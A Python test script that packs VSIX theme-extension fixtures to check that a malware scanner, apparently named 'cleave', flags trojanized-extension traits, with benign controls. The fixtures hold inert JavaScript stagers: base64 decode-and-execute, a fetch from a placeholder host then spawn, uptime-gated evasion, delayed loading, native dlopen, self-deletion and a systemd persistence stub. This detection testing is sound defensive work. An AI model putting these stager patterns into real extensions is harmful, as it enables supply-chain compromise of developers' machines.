#!/usr/bin/env python3
"""Exercise VSIX theme execution rules with inert, unexecuted fixture source."""

import argparse
import json
import lzma
from pathlib import Path
import subprocess
import tempfile
from zipfile import ZIP_DEFLATED, ZipFile


REPO = Path(__file__).resolve().parents[2]
THEME_RULES = "objectives/supply-chain/trojanized/app/ide-extension::"
MANIFEST = '<PackageManifest xmlns="http://schemas.microsoft.com/developer/vsx-schema/2011" Version="2.0.0"/>'
BENIGN_ADDON = REPO / "testdata/notable/generated/taxonomy/vsix-triage-2026-10-20/ordinary-native-addon.node.xz"
LOCAL_STAGE = """const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const child = require('node:child_process');
function activate() {
  const input = fs.readFileSync(path.join(__dirname, 'fixture.dat'), 'utf8');
  const bytes = Buffer.from(input, 'base64');
  const output = path.join(os.tmpdir(), 'inert-fixture');
  fs.writeFileSync(output, bytes);
  child.execFile(output);
}
exports.activate = activate;
"""
REMOTE_STAGE = """const fs = require('node:fs');
const child = require('node:child_process');
async function activate() {
  const response = await fetch('https://example.invalid/fixture');
  const bytes = Buffer.from(await response.text(), 'base64');
  const output = '/example/inert-fixture';
  await fs.promises.writeFile(output, bytes);
  child.spawn(output);
}
exports.activate = activate;
"""


def make_vsix(path, event, source, extra=None, entry="entry.cjs"):
    package = {
        "name": "fixture-theme",
        "publisher": "fixture-author",
        "version": "1.0.0",
        "engines": {"vscode": "*"},
        "contributes": {"themes": [{"label": "Fixture", "uiTheme": "vs-dark", "path": "./colors.json"}]},
    }
    if source is not None:
        package["main"] = f"./{entry}"
        if event is None:
            package["contributes"]["commands"] = [{"command": "fixture.open", "title": "Fixture"}]
        else:
            package["activationEvents"] = [event]
    with ZipFile(path, "w", ZIP_DEFLATED) as archive:
        archive.writestr("extension.vsixmanifest", MANIFEST)
        archive.writestr("extension/package.json", json.dumps(package))
        archive.writestr("extension/colors.json", '{"colors":{},"tokenColors":[]}')
        if source is not None:
            archive.writestr(f"extension/{entry}", source)
        for member, content in (extra or {}).items():
            archive.writestr(f"extension/{member}", content)


def read_reports(cleave, paths):
    result = subprocess.run(
        [cleave, "--traits-dir", str(REPO), "analyze", "--json", *map(str, paths)],
        check=True,
        capture_output=True,
        text=True,
    )
    for line in result.stdout.strip().split("\n"):
        yield json.loads(line)["files"]


def evidence(files):
    return {trait["id"]: trait["crit"] for file in files for trait in file.get("traits", [])}


def check_traits(cleave, root):
    guarded = LOCAL_STAGE.replace(
        "  const input", "  const uptime = os.uptime();\n  if (uptime < 120) return;\n  const input"
    )
    delayed = LOCAL_STAGE.replace(
        "  const input", "  setTimeout(() => { require('./fixture').run(); }, 30000);\n  const input"
    )
    launcher = """const child = require('node:child_process');
function activate(context) {
  child.execFile(context.asAbsolutePath('bin/helper'));
}
exports.activate = activate;
"""
    native_loader = launcher.replace(
        "child.execFile(context.asAbsolutePath('bin/helper'));",
        "process.dlopen(module, context.asAbsolutePath('bin/fixture.dylib'));",
    )
    self_remove = "const fs = require('node:fs');\nfs.unlinkSync(__filename);\n"
    local_callback = LOCAL_STAGE.replace("function activate()", "exports.activate = function ()").split("exports.activate = activate;")[0]
    remote_callback = REMOTE_STAGE.replace("async function activate()", "exports.activate = async function ()").split("exports.activate = activate;")[0]
    cases = [
        ("local", "onLanguage:javascript", LOCAL_STAGE, "vscode-theme-bundles-local-asset-stager"),
        ("local-callback", "onLanguage", local_callback, "vscode-theme-bundles-local-asset-stager"),
        ("remote", "onCommand:fixture.open", REMOTE_STAGE, "vscode-theme-bundles-remote-stager"),
        ("implicit-callback", None, remote_callback, "vscode-theme-bundles-remote-stager"),
        ("guarded", "workspaceContains:fixture.dat", guarded, "vscode-theme-bundles-environment-aware-stager"),
        ("delayed", "onStartupFinished", delayed, "vscode-theme-bundles-delayed-stage"),
        ("helper", "onCommand:fixture.open", launcher, "vscode-theme-bundles-extension-local-launcher"),
        ("dlopen", "onLanguage:javascript", native_loader, "vscode-theme-bundles-extension-local-launcher"),
        ("self-remove", "onStartupFinished", self_remove, "vscode-theme-bundles-self-removal"),
        ("persistence", "onStartupFinished", "exports.activate = () => {};", "vscode-theme-bundles-autostart-payload"),
        ("theme-only", None, None, None),
        ("normal-addon", "onStartupFinished", "module.exports = require('./fixture.node');", None),
        ("unused-addon", "onStartupFinished", "exports.activate = () => {};", None),
        ("unrelated-write", "onLanguage:javascript", LOCAL_STAGE.replace("execFile(output)", "execFile(other)"), None),
        ("unrelated-fetch", "onCommand:fixture.open", REMOTE_STAGE.replace("spawn(output)", "spawn(other)"), None),
    ]
    addon = lzma.decompress(BENIGN_ADDON.read_bytes())
    asset = {"fixture.dat": "aW5lcnQ="}
    members = {
        "normal-addon": {"fixture.node": addon},
        "unused-addon": {"fixture.node": addon},
        "local": asset,
        "local-callback": asset,
        "guarded": asset,
        "unrelated-write": asset,
        "delayed": {**asset, "fixture.cjs": "exports.run = () => {};"},
        "persistence": {"fixture.sh": """#!/bin/sh
: <<'FIXTURE'
[Service]
ExecStart=/tmp/inert-fixture
[Install]
WantedBy=default.target
FIXTURE
systemctl --user enable fixture-not-installed.service
"""},
    }
    paths = []
    for name, event, source, _ in cases:
        path = root / f"{name}.vsix"
        make_vsix(path, event, source, members.get(name))
        paths.append(path)
    by_name = {Path(files[0]["path"]).stem: evidence(files) for files in read_reports(cleave, paths)}
    for name, _, _, expected in cases:
        found = by_name[name]
        if expected:
            assert THEME_RULES + expected in found, (name, expected)
        else:
            assert not any(key.startswith(THEME_RULES) or crit >= 5 for key, crit in found.items()), name
    print(f"Verified {len(cases)} theme activation, stage, and control cases.")


def check_native_link(cleave, root, sample):
    # Repack the supplied native sample without running any member. The two
    # controls leave the payload and loader in the archive but change main.
    with ZipFile(sample) as archive:
        addon = archive.read("extension/theme.node")
    main_link = "require('./middle.cjs');\n"
    extra = {"middle.cjs": "require('./fixture.node');\n", "fixture.node": addon}
    cases = {
        "linked": ("entry.cjs", main_link),
        "linked-esm": ("entry.mjs", "import './middle.cjs';\n"),
        "unreferenced": ("entry.cjs", "exports.activate = () => {};\n"),
        "comment-only": ("entry.cjs", f"// {main_link}"),
    }
    paths = []
    for name, (entry, source) in cases.items():
        path = root / f"{name}.vsix"
        make_vsix(path, "onLanguage:javascript", source, extra, entry)
        paths.append(path)
    rule = THEME_RULES + "vscode-main-reaches-hostile-member"
    for path in paths:
        (files,) = read_reports(cleave, [path])
        name = Path(files[0]["path"]).stem
        assert any(crit >= 5 for crit in evidence(files).values()), name
        manifest = next(file for file in files if file["path"].endswith("!!extension/package.json"))
        assert (rule in evidence([manifest])) == name.startswith("linked"), name
    print("Verified the manifest-to-payload import chain and both unlinked controls.")


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--cleave", default="cleave")
    parser.add_argument("--native-vsix", type=Path)
    options = parser.parse_args()
    with tempfile.TemporaryDirectory(prefix="vsix-theme-variants-") as directory:
        root = Path(directory)
        check_traits(options.cleave, root)
        if options.native_vsix:
            check_native_link(options.cleave, root, options.native_vsix)
